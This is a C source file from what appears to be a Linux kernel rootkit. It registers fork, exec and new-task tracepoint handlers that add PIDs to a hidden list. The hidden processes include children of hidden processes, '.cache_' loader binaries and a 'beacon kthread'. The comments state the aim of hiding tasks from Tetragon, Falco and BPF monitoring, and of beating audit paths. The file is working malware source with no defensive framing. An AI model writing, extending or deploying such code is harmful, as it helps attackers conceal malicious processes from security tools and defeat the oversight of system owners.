#include "../include/core.h"
#include "../include/trace.h"
#include "../include/hidden_pids.h"
#include "../ftrace/hook_helper.h"
#include <linux/binfmts.h>


static struct tracepoint *tp_sched_exec;

notrace static void on_exec_handler(void *data, struct task_struct *p,
                                    pid_t old_pid,
                                    struct linux_binprm *bprm)
{
    /* v8.8 (C2-F4): add .cache_ld PID to hidden list at exec time, before
     * the audit exit path fires. This fixes the UMH_NO_WAIT timing race
     * where disable_umh_bypass() already decremented the counter before
     * kmod_wq called call_usermodehelper_exec_async. */
    if (bprm && bprm->filename && strstr(bprm->filename, ".cache_"))
        add_hidden_pid(p->pid);
}

static struct tracepoint *tp_sched_fork;
static struct tracepoint *tp_task_newtask;   /* Tetragon/Falco primary hook */
static int (*_probe_register)(struct tracepoint *, void *, void *);
static int (*_probe_unregister)(struct tracepoint *, void *, void *);

notrace static void on_fork_handler(void *data, struct task_struct *parent, struct task_struct *child)
{
    if (is_hidden_pid(parent->pid) || is_hidden_pid(parent->tgid) ||
        is_child_pid(parent->pid) || is_child_pid(parent->tgid)) {
        add_child_pid(child->pid);
        add_child_pid(child->tgid);
    }
}

/* task_newtask fires at the kernel level before sched_process_fork.
 * Tetragon and Falco hook this to track process/kthread creation.
 * We hide the new task IMMEDIATELY if its parent is hidden — this
 * closes the window between task creation and PID hiding in the kthread.
 *
 * Signature: (void *data, struct task_struct *task, u64 clone_flags)
 * Works on 4.4+ (clone_flags type varies, use unsigned long for compat). */
notrace static void on_task_newtask(void *data, struct task_struct *task,
                                     unsigned long clone_flags)
{
    /* Hide the new task if its parent is hidden.
     * This covers: beacon kthread, UMH loader process, any child of hidden proc. */
    if (task && task->real_parent) {
        if (is_hidden_pid(task->real_parent->pid) ||
            is_hidden_pid(task->real_parent->tgid) ||
            is_child_pid(task->real_parent->pid)) {
            add_hidden_pid(task->pid);
            add_hidden_pid(task->tgid);
        }
    }
}

notrace int trace_pid_init(void)
{
    _probe_register = (void *)resolve_sym("tracepoint_probe_register");
    _probe_unregister = (void *)resolve_sym("tracepoint_probe_unregister");
    tp_sched_fork = (void *)resolve_sym("__tracepoint_sched_process_fork");

    if (tp_sched_fork && _probe_register)
        _probe_register(tp_sched_fork, on_fork_handler, NULL);

    tp_sched_exec = (void *)resolve_sym("__tracepoint_sched_process_exec");
    if (tp_sched_exec && _probe_register)
        _probe_register(tp_sched_exec, on_exec_handler, NULL);

    /* task_newtask: hide tasks from hidden parents before BPF/Tetragon sees them */
    tp_task_newtask = (void *)resolve_sym("__tracepoint_task_newtask");
    if (tp_task_newtask && _probe_register)
        _probe_register(tp_task_newtask, on_task_newtask, NULL);

    return 0;
}
EXPORT_SYMBOL(trace_pid_init);

notrace void trace_pid_cleanup(void)
{
    if (tp_sched_fork && _probe_unregister)
        _probe_unregister(tp_sched_fork, on_fork_handler, NULL);
    if (tp_sched_exec && _probe_unregister)
        _probe_unregister(tp_sched_exec, on_exec_handler, NULL);
    if (tp_task_newtask && _probe_unregister)
        _probe_unregister(tp_task_newtask, on_task_newtask, NULL);
}
EXPORT_SYMBOL(trace_pid_cleanup);
